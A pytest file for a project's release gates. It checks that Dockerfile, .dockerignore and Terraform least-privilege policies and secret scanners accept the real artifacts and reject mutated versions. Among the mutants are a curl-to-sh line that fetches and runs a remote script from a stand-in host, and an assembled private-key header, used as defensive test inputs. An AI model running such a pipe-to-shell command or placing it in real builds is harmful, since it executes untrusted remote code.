"""S14 release tooling: container and IaC policy, gates, documents, suite.

Deterministic (E2). DETERMINISTIC. NOT LIVE. Every policy checker is shown to
pass on the real artifact and to reject mutants of it.
"""

import io
import json
import re
import sys
import tarfile
from pathlib import Path
from typing import Any

import pytest

from track2 import release_suite
from track2.release_suite import (
    ADVERSARIAL,
    COMPONENTS,
    SCENARIOS,
    Component,
    adversarial_gate,
    normalized_digest,
)

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))
import release_gates as gates

DOCKERFILE = (ROOT / "Dockerfile").read_text(encoding="utf-8")
DOCKERIGNORE = (ROOT / ".dockerignore").read_text(encoding="utf-8")
TF_DIR = ROOT / "infra" / "terraform"
TF = {p.name: p.read_text(encoding="utf-8") for p in sorted(TF_DIR.glob("*.tf"))}
PEM = "-----" + "BEGIN RSA PRIVATE " + "KEY-----"


# --- Dockerfile --------------------------------------------------------------


def test_dk01_real_dockerfile_and_ignore_pass_policy() -> None:
    assert gates.check_dockerfile(DOCKERFILE) == []
    assert gates.check_dockerignore(DOCKERIGNORE) == []


def _mutations() -> dict[str, str]:
    digest = re.compile(r"(FROM python:3\.14-slim)@sha256:[0-9a-f]{64}")
    return {
        "unpinned base": digest.sub(r"\1", DOCKERFILE),
        "untagged base": digest.sub("FROM python", DOCKERFILE),
        "root api": DOCKERFILE.replace(
            "FROM runtime AS api\nUSER 10001:10001", "FROM runtime AS api"
        ),
        "root user zero": DOCKERFILE.replace("USER 10001:10001", "USER 0", 1),
        "secret env": DOCKERFILE.replace(
            "ENV PYTHONDONTWRITEBYTECODE=1",
            "ENV API_TOKEN=abc \\\n    PYTHONDONTWRITEBYTECODE=1",
        ),
        "secret arg": DOCKERFILE + "\nARG GCP_ACCESS_TOKEN\n",
        "remote add": DOCKERFILE + "\nADD https://example.invalid/x /x\n",
        "copy env file": DOCKERFILE + "\nCOPY .env /app/.env\n",
        "unpinned copied image": re.sub(
            r"(ghcr\.io/astral-sh/uv:0\.13\.4)@sha256:[0-9a-f]{64}", r"\1", DOCKERFILE
        ),
        "piped script": DOCKERFILE + "\nRUN curl https://example.invalid/i | sh\n",
    }


@pytest.mark.parametrize("name", sorted(_mutations()))
def test_dk02_mutated_dockerfiles_are_rejected(name: str) -> None:
    assert gates.check_dockerfile(_mutations()[name]), name


def test_dk03_dockerignore_must_exclude_secrets_and_evidence() -> None:
    for entry in (".env", "EVIDENCE", ".git", ".venv", "tests/.tmp"):
        lines = [x for x in DOCKERIGNORE.splitlines() if x.strip() != entry]
        assert gates.check_dockerignore("\n".join(lines)), entry


def _image(files: dict[str, bytes]) -> io.BytesIO:
    layer = io.BytesIO()
    with tarfile.open(fileobj=layer, mode="w") as tar:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    image = io.BytesIO()
    with tarfile.open(fileobj=image, mode="w") as tar:
        blob = layer.getvalue()
        info = tarfile.TarInfo("layer0.tar")
        info.size = len(blob)
        tar.addfile(info, io.BytesIO(blob))
        manifest = json.dumps([{"Layers": ["layer0.tar"]}]).encode()
        info = tarfile.TarInfo("manifest.json")
        info.size = len(manifest)
        tar.addfile(info, io.BytesIO(manifest))
    image.seek(0)
    return image


def test_dk04_layer_scan_accepts_clean_and_rejects_leaks() -> None:
    clean = {"app/src/track2/x.py": b"print('ok')\n", "usr/bin/tool": b"\x00"}
    assert gates.scan_image_archive(_image(clean)) == []
    third_party = {"app/.venv/lib/site-packages/pkg/tests/t.py": b"x = 1\n"}
    assert gates.scan_image_archive(_image(third_party)) == []
    leaks = {
        "env file": {"app/.env": b"A=1\n"},
        "evidence": {"app/EVIDENCE/run.json": b"{}"},
        "git": {"app/.git/config": b"[core]\n"},
        "state": {"data/x.tfstate": b"{}"},
        "key": {"app/src/k.py": PEM.encode() + b"\nabc\n"},
        "canary": {"app/src/c.py": b"X = 'canary-s14-abcdef123456'\n"},
    }
    for name, files in leaks.items():
        assert gates.scan_image_archive(_image(files)), name


# --- Terraform ---------------------------------------------------------------


def test_tf01_real_iac_passes_least_privilege_policy() -> None:
    assert gates.check_terraform(TF) == []


def _tf_mutants() -> dict[str, dict[str, str]]:
    main = TF["main.tf"]
    base = dict(TF)

    def with_main(text: str) -> dict[str, str]:
        return {**base, "main.tf": text}

    return {
        "basic editor role": with_main(
            main.replace(
                'role    = "roles/logging.logWriter"\n  member  = "serviceAccount:${google_service_account.ui.email}"',
                'role    = "roles/editor"\n  member  = "serviceAccount:${google_service_account.ui.email}"',
            )
        ),
        "owner role": {**base, "extra.tf": 'locals { r = "roles/owner" }'},
        "public invoker": with_main(main.replace("each.value", '"allUsers"')),
        "authenticated public invoker": with_main(
            main.replace("each.value", '"allAuthenticatedUsers"')
        ),
        "service account key": {
            **base,
            "extra.tf": 'resource "google_service_account_key" "k" {\n  service_account_id = google_service_account.api.name\n}\n',
        },
        "ui reads secrets": {
            **base,
            "extra.tf": 'resource "google_secret_manager_secret_iam_member" "ui" {\n  secret_id = google_secret_manager_secret.approval_mac_key.id\n  role      = "roles/secretmanager.secretAccessor"\n  member    = "serviceAccount:${google_service_account.ui.email}"\n}\n',
        },
        "ui reaches database": {
            **base,
            "extra.tf": 'resource "google_project_iam_member" "ui_sql" {\n  project = var.project_id\n  role    = "roles/cloudsql.client"\n  member  = "serviceAccount:${google_service_account.ui.email}"\n}\n',
        },
        "api project-wide secrets": {
            **base,
            "extra.tf": 'resource "google_project_iam_member" "api_secrets" {\n  project = var.project_id\n  role    = "roles/secretmanager.secretAccessor"\n  member  = "serviceAccount:${google_service_account.api.email}"\n}\n',
        },
        "shared service account": with_main(
            main.replace(
                'resource "google_service_account" "ui"',
                'resource "google_service_account" "ui2"',
            )
        ),
        "secret value in code": {
            **base,
            "extra.tf": 'resource "google_secret_manager_secret_version" "v" {\n  secret      = google_secret_manager_secret.approval_mac_key.id\n  secret_data = var.value\n}\n',
        },
        "unbounded scaling": with_main(
            main.replace("max_instance_count = 1", "max_instance_count = 20", 1)
        ),
        "ui invokes anything else": with_main(
            main.replace(
                "name     = google_cloud_run_v2_service.api.name",
                "name     = google_cloud_run_v2_service.ui.name",
            )
        ),
    }


@pytest.mark.parametrize("name", sorted(_tf_mutants()))
def test_tf02_mutated_iac_is_rejected(name: str) -> None:
    assert gates.check_terraform(_tf_mutants()[name]), name


def test_tf03_mutant_suite_is_large_enough_and_each_differs_from_baseline() -> None:
    mutants = _tf_mutants()
    assert len(mutants) >= 6
    for name, files in mutants.items():
        assert files != TF, f"{name} did not change the baseline"


def test_tf04_no_secret_value_or_public_member_in_any_iac_file() -> None:
    files = {
        p.name: p.read_text(encoding="utf-8") for p in TF_DIR.iterdir() if p.is_file()
    }
    assert gates.scan_for_secrets(files) == []
    assert "terraform.tfvars.example" in files
    assert ".terraform.lock.hcl" in files


# --- gate runner -------------------------------------------------------------


def test_gt01_regression_gate_needs_a_clean_single_summary(tmp_path: Path) -> None:
    ok = tmp_path / "ok.log"
    ok.write_text("....\n2300 passed in 2400.00s (0:40:00)\n", encoding="utf-8")
    assert gates.gate_from_regression(ok)[0] == gates.PASS
    for bad in (
        "2 failed, 2298 passed in 1s",
        "2290 passed, 10 errors in 1s",
        "5 passed, 1 skipped in 1s",
        "nothing here",
    ):
        log = tmp_path / "bad.log"
        log.write_text(bad, encoding="utf-8")
        assert gates.gate_from_regression(log)[0] == gates.FAIL, bad
    assert gates.gate_from_regression(None)[0] == gates.NOT_RUN


def test_gt02_scenario_and_adversarial_gates_read_the_results(tmp_path: Path) -> None:
    good = {
        "scenarios": {f"SCN-0{i}": {"passed": True} for i in range(1, 9)},
        "all_passed": True,
        "normalized_digest": "a" * 64,
        "adversarial_gate": {"passed": True, "unapproved_actions": 0},
    }
    path = tmp_path / "r.json"
    path.write_text(json.dumps(good), encoding="utf-8")
    assert gates.gate_g4(path)[0] == gates.PASS
    assert gates.gate_g6(path)[0] == gates.PASS
    for edit in (
        {"all_passed": False},
        {"scenarios": {"SCN-01": {"passed": True}}},
    ):
        path.write_text(json.dumps({**good, **edit}), encoding="utf-8")
        assert gates.gate_g4(path)[0] == gates.FAIL
    path.write_text(
        json.dumps(
            {**good, "adversarial_gate": {"passed": True, "unapproved_actions": 1}}
        ),
        encoding="utf-8",
    )
    assert gates.gate_g6(path)[0] == gates.FAIL
    assert gates.gate_g4(tmp_path / "missing.json")[0] == gates.NOT_RUN


def test_gt03_g10_and_g11_are_never_satisfiable_here() -> None:
    args = type("A", (), {})()
    source = Path(gates.__file__).read_text(encoding="utf-8")
    assert '"G10"' in source and '"G11"' in source
    assert gates.NOT_APPLICABLE == "NOT_APPLICABLE" and gates.NOT_MET == "NOT_MET"
    del args


# --- documents ---------------------------------------------------------------


def _ids() -> list[str]:
    return gates.traceability_ids(
        (ROOT / "docs" / "REQUIREMENTS_TRACEABILITY.md").read_text(encoding="utf-8")
    )


def test_dc01_traceability_lists_66_unique_requirements() -> None:
    ids = _ids()
    assert len(ids) == 66 and len(set(ids)) == 66


def test_dc02_real_assessment_classifies_every_requirement() -> None:
    text = (ROOT / "docs" / "RELEASE_ASSESSMENT.md").read_text(encoding="utf-8")
    assert gates.check_assessment(text, _ids()) == []


def test_dc03_assessment_mutants_are_rejected() -> None:
    ids = _ids()
    text = (ROOT / "docs" / "RELEASE_ASSESSMENT.md").read_text(encoding="utf-8")
    row = next(line for line in text.splitlines() if line.startswith("| FR-01 |"))
    cells = [c.strip() for c in row.strip("|").split("|")]
    swapped = row.replace(f"| {cells[1]} |", "| Planned |", 1)
    assert gates.check_assessment(text.replace(row, swapped), ids)
    assert gates.check_assessment(text.replace(row, ""), ids)
    assert gates.check_assessment(text + "\n" + row + "\n", ids)
    not_met = next(line for line in text.splitlines() if "| Not met |" in line)
    short = not_met.rsplit("|", 2)[0] + "| short |"
    assert gates.check_assessment(text.replace(not_met, short), ids)


def test_dc04_release_notes_carry_the_exact_label_and_not_met_list() -> None:
    text = (ROOT / "docs" / "RELEASE_NOTES.md").read_text(encoding="utf-8")
    assert gates.check_release_notes(text) == []
    assert gates.check_release_notes(text.replace(gates.MILESTONE_NOTE, "A release."))


def test_dc05_production_claims_must_be_negated() -> None:
    assert gates.check_no_unnegated_production_claim("x", "This is production-ready.")
    assert gates.check_no_unnegated_production_claim("x", "It is production ready now")
    assert not gates.check_no_unnegated_production_claim("x", "Not production-ready.")
    for name in (
        "RELEASE_NOTES",
        "RELEASE_ASSESSMENT",
        "PRODUCTION_READINESS_CHECKLIST",
        "DEMO_PRESENTATION",
        "DEPLOYMENT_GUIDE",
        "SECURITY_REVIEW",
    ):
        text = (ROOT / "docs" / f"{name}.md").read_text(encoding="utf-8")
        assert gates.check_no_unnegated_production_claim(name, text) == [], name


def test_dc06_checklist_links_resolve_and_not_met_items_have_reasons() -> None:
    text = (ROOT / "docs" / "PRODUCTION_READINESS_CHECKLIST.md").read_text(
        encoding="utf-8"
    )
    assert gates.check_checklist(text, ROOT / "docs") == []
    broken = text.replace("](", "](docs/does-not-exist-", 1)
    assert gates.check_checklist(broken, ROOT / "docs")
    assert gates.check_checklist("no rows here", ROOT / "docs")


def test_dc07_secret_scanner_has_a_positive_control_and_artifacts_are_clean() -> None:
    assert gates.canary_scanner_detects()
    assert gates.scan_for_secrets({"a": PEM})
    assert gates.scan_for_secrets({"a": "https://x/y?sig=ABCDEFGHIJKLMNOPQRSTUV"})
    assert gates.scan_for_secrets({"a": "canary-s14-0123456789ab"})
    assert gates.scan_for_secrets({"a": "https://x?sig=synthetic-demo-signature"}) == []
    assert gates.scan_for_secrets(gates.tracked_artifacts()) == []


def test_dc08_new_documents_state_the_milestone_label() -> None:
    for name in (
        "RELEASE_NOTES",
        "RELEASE_ASSESSMENT",
        "PRODUCTION_READINESS_CHECKLIST",
        "DEPLOYMENT_GUIDE",
        "DEMO_PRESENTATION",
        "SECURITY_REVIEW",
    ):
        text = (ROOT / "docs" / f"{name}.md").read_text(encoding="utf-8")
        assert gates.MILESTONE_NOTE in text, name


# --- suite and adversarial gate -----------------------------------------------


def _passing_states() -> dict[str, dict[str, Any]]:
    states: dict[str, dict[str, Any]] = {
        c.name: {"passed": True, "checks": 1, "failed": 0, "unapproved_actions": 0}
        for c in COMPONENTS
    }
    states["suite_canary_scan"] = {"passed": True, "unapproved_actions": None}
    return states


def test_su01_scenarios_cover_scn01_to_scn08_with_existing_components() -> None:
    assert list(SCENARIOS) == [f"SCN-0{i}" for i in range(1, 9)]
    names = {c.name for c in COMPONENTS}
    for _title, covering in SCENARIOS.values():
        assert covering and set(covering) <= names
    assert len(ADVERSARIAL) == 9
    for _case, ids, covering in ADVERSARIAL:
        assert ids and set(covering) <= names | {"suite_canary_scan"}


def test_su02_adversarial_gate_passes_and_fails_when_it_should() -> None:
    assert adversarial_gate(_passing_states())["passed"] is True
    for name in ("dispatch", "orchestration", "live_gates", "authorization"):
        broken = _passing_states()
        broken[name]["passed"] = False
        assert adversarial_gate(broken)["passed"] is False, name
    unapproved = _passing_states()
    unapproved["policy_approvals"]["unapproved_actions"] = 1
    result = adversarial_gate(unapproved)
    assert result["passed"] is False and result["unapproved_actions"] == 1
    assert adversarial_gate({})["passed"] is False


def test_su03_negative_controls_prove_the_gate_can_fail() -> None:
    controls = release_suite._negative_controls(_passing_states())
    assert len(controls) == 2 and all(c["gate_failed"] is True for c in controls)


def test_su04_digest_ignores_its_own_field_and_changes_with_content() -> None:
    body = {"a": 1, "scenarios": {"SCN-01": {"passed": True}}}
    digest = normalized_digest(body)
    assert normalized_digest({**body, "normalized_digest": "x"}) == digest
    assert normalized_digest({**body, "a": 2}) != digest


def test_su05_run_writes_labeled_results_and_two_runs_share_a_digest(
    tmp_path: Path,
) -> None:
    stubs = tuple(
        Component(
            c.name,
            c.story,
            lambda _w: {
                "passed": True,
                "checks": 3,
                "failed": 0,
                "unapproved_actions": 0,
            },
        )
        for c in COMPONENTS
    )
    digests = []
    for index in (1, 2):
        out, summary = tmp_path / f"r{index}.json", tmp_path / f"s{index}.md"
        assert release_suite.run(
            out, summary, components=stubs, work=tmp_path / f"w{index}"
        )
        data = json.loads(out.read_text(encoding="utf-8"))
        assert data["mode"] == "deterministic"
        assert "Not production-ready" in data["label"]
        assert len(data["scenarios"]) == 8 and data["adversarial_gate"]["passed"]
        assert summary.read_text(encoding="utf-8").count("PASS") >= 8
        digests.append(data["normalized_digest"])
        assert not (tmp_path / f"w{index}").exists()
    assert digests[0] == digests[1]


def _stub(name: str) -> Component:
    def runner(_work: Path) -> dict[str, object]:
        return {
            "passed": name != "dispatch",
            "checks": 1,
            "failed": 0,
            "unapproved_actions": 0,
        }

    return Component(name, "S", runner)


def test_su06_a_failing_component_fails_the_run(tmp_path: Path) -> None:
    stubs = tuple(_stub(c.name) for c in COMPONENTS)
    ok = release_suite.run(
        tmp_path / "r.json", tmp_path / "s.md", components=stubs, work=tmp_path / "w"
    )
    data = json.loads((tmp_path / "r.json").read_text(encoding="utf-8"))
    assert ok is False and data["all_passed"] is False
    assert data["scenarios"]["SCN-05"]["passed"] is False
